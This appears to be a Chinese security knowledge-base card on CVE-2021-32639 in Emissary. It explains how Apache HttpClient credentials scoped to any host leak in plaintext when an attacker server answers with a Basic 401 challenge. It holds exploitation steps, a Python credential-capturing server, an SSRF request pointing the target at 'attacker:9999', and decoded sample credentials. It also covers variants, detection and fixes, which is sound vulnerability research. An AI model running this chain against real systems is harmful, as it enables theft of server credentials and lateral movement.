---
id: web-java-component-apache-httpclient-credential-provider-anyscope-basic-leak
title: Apache HttpClient 凭据提供者按 ANY_HOST 预置凭据 + 认证方案由服务器响应决定：外连到攻击者服务器即被 Basic 挑战套出明文凭据
type: scenario
domain: web
path: web/java/component
technique: apache-httpclient-anyscope-authscheme-negotiation-credential-leak
tags:
- java
- apache-httpclient
- credentials-provider
- authscheme
- basic-auth
- digest-auth
- ssrf
- credential-leak
cve:
- CVE-2021-32639
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V889
  verified_at: '2026-11-17T04:57:38+08:00'
  notes: 已对照原文与图片核对：原文明确给出可复用条件——凭据以 AuthScope.ANY_HOST/ANY_PORT 预置（图01源码）、认证方案由服务器响应决定，原文实测攻击者服务器返回 Basic 挑战后收到 Base64 凭据（图02 ZW1pc3Nhcnk6ZW1pc3NhcnkxMjM= 解码 emissary:emissary123），最终危害已打通非理论链；与 SSRF 入口卡分属不同复用层，保留 high confidence。原文未给受影响版本，未设 affected_versions
url: /docs/web/java/component/web-java-component-apache-httpclient-credential-provider-anyscope-basic-leak/
draft: false
kb_aliases:
- Apache HttpClient 凭据泄露
- AuthScope.ANY_HOST 凭据外泄
- 认证方案协商降级
- digest 转 basic 凭据泄露
- CredentialsProvider ANY_HOST
- Emissary 凭据窃取
---

## 一句话结论

Java 应用使用 Apache HttpClient 并通过默认 `CredentialsProvider` 以 `AuthScope.ANY_HOST/ANY_PORT` 预置统一凭据时，凭据作用域覆盖任意主机端口；而客户端不固定认证方案、按服务器的 401 挑战（`WWW-Authenticate`）决定方案。攻击者只要让被攻击应用向自己的服务器发一次请求，并返回 `Basic` 挑战，HttpClient 就会把预置账号口令以 Base64（明文）塞进 `Authorization` 头发过来——与 SSRF 结合即完成服务端凭据窃取。

## 原理

- Emissary 的 `EmissaryClient` 从 Jetty 的 `jetty-users.properties` 用户域读取 `username/password`，构造 `UsernamePasswordCredentials`，并以 `new AuthScope(AuthScope.ANY_HOST, AuthScope.ANY_PORT, REALM)` 放进 `CRED_PROV`，随后把 `CRED_PROV` 设为主 HttpClient 的默认凭据提供者：
  ```java
  final Credentials cred = new UsernamePasswordCredentials(USERNAME, decodedPassword);
  CRED_PROV.setCredentials(new AuthScope(AuthScope.ANY_HOST, AuthScope.ANY_PORT, REALM), cred);
  CLIENT = HttpClientBuilder.create()
          .setConnectionManager(CONNECTION_MANAGER)
          .setDefaultCredentialsProvider(CRED_PROV)
          .setDefaultRequestConfig(REQUEST_CONFIG).build();
  ```
  `ANY_HOST/ANY_PORT` 意味着这组凭据对任何主机的任何端口都“适用”，不限于自身目录服务节点。
- HttpClient 的认证方案不是配置固定的，而是根据服务器的 `401 + WWW-Authenticate` 响应动态选择（认证方案协商）。凭据提供者只声明“哪些主机可用什么凭据”，不限制服务端可选的 scheme。
- 攻击者服务器对请求返回 `401 Unauthorized`，附 `WWW-Authenticate: Basic realm="..."`，HttpClient 便按 Basic 方案重发请求，把 `username:password` 做 Base64 放在 `Authorization: Basic ...` 头里。Base64 不是加密，攻击者服务器日志里直接可读——由此从“摘要认证”降级/切换到“基本认证”，泄露服务器凭证。
- 即使应用把默认方案期望为 Digest，服务端的挑战才是决定因素；这正是“认证方法混淆（auth method confusion）”的成因。官方后续修复即把客户端限定为只允许 Digest 方案，使同一 SSRF 不再能套出凭据。

## 触发条件

- 目标应用使用 Apache HttpClient，且默认 `CredentialsProvider` 中存在覆盖攻击者地址的凭据（典型是 `AuthScope.ANY_HOST/ANY_PORT`，或攻击者地址恰好落在已配置的作用域内）。
- 攻击者能让目标应用向自己控制的 URL 发起 HTTP 请求：SSRF、webhook/回调地址、远程资源抓取、跟随 302 跳转等均可。
- 攻击者服务器能对请求返回 401 挑战（`WWW-Authenticate: Basic`）。

## 利用步骤

1. 先取得一个“能让目标向任意 URL 发 HTTP 请求”的原语。以 Emissary 为例即 `/RegisterPeer.action` 的 `directoryName`/`targetDir` 注入（见关联卡）。
2. 在攻击者主机上起一个 HTTP 服务：对任意请求返回 `401`，响应头 `WWW-Authenticate: Basic realm="x"`，并打印收到的 `Authorization` 头。
3. 让目标的 SSRF 指向该服务：`directoryName=foo.bar.baz.http://attacker:9999/&targetDir=http://localhost:8001/DirectoryPlace`。
4. HttpClient 收到 401 Basic 挑战后重发请求，攻击者服务器日志中出现 `Authorization: Basic <base64>`。
5. Base64 解码得到 `user:password`（实测输出为 `emissary:emissary123`），用它登录目标应用/复用凭据横向。
6. 若第一次挑战为 Digest 而被修复为“只允许 Digest”，可继续尝试其它 scheme 或改走其它能控制响应的通道；修复前的通用做法就是选择服务端最“便宜”的 Basic 挑战。

## PoC

最小恶意认证服务器（Python 3，伪代码即本文复现方式）：

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        self.send_response(401)
        self.send_header("WWW-Authenticate", 'Basic realm="x"')
        self.end_headers()
    def handle(self):
        auth = self.headers.get("Authorization")
        if auth: print("Received:", auth)   # Basic ZW1pc3Nhcnk6ZW1pc3NhcnkxMjM=
        super().handle()
HTTPServer(("0.0.0.0", 9999), H).serve_forever()
```

触发 SSRF 指向该服务器：

```http
POST /emissary/RegisterPeer.action HTTP/1.1
Host: localhost:8001
Content-Type: application/x-www-form-urlencoded

directoryName=foo.bar.baz.http://attacker:9999/&targetDir=http://localhost:8001/DirectoryPlace
```

攻击者服务器观察到的输出（Base64 `ZW1pc3Nhcnk6ZW1pc3NhcnkxMjM=` 即 `emissary:emissary123`）：

```
Received: ZW1pc3Nhcnk6ZW1pc3NhcnkxMjM=
Received: emissary:emissary123
```

## 变体与关联

- 关联：[[web-generic-ssrf-emissary-cve-2021-32639-registerpeer-directory-lookup]]——SSRF 入口侧；本卡是同一链路的凭据窃取半程，单独抽出因为任何能让目标外连到攻击者服务器的原语都可复用。
- 变体：携带预置凭据的 HttpClient 若允许跟随 3xx 重定向，攻击者可先返回 302 把请求引到自己主机，再发 Basic 挑战，无需目标原语直接指向攻击者。
- 变体：NTLM/SPNEGO 等 Windows 集成认证场景下，ANY_HOST 作用域的凭据/机器账户会被挑战到攻击者主机，等价于 NTLM relay 的凭据外泄面。
- 边界：攻击者地址不在凭据作用域内、或客户端显式固定 `AuthSchemes` 且只允许 Digest/其它非明文方案时，本手法不成立；凭据为匿名/默认低权账号时危害相应降低。

## 检测与防御

- 禁止用 `AuthScope.ANY_HOST/ANY_PORT` 预置真实凭据；凭据必须绑定到具体 host、port、realm（如仅绑定目录服务节点地址）。
- 显式固定认证方案（如把所有请求的 `AuthSchemes` 限定为 Digest，或使用 `TargetAuthenticationStrategy` 拒绝 Basic），不接受服务器自由协商到明文方案。
- 关闭跨主机自动重定向携带认证；对出站请求做目标白名单与协议限制。
- 检测：进程向非业务目标发起 HTTP 并在收到 401 后重发；出站请求中出现 `Authorization: Basic`；Jetty 用户域凭据出现在与目录服务无关的外部请求中。
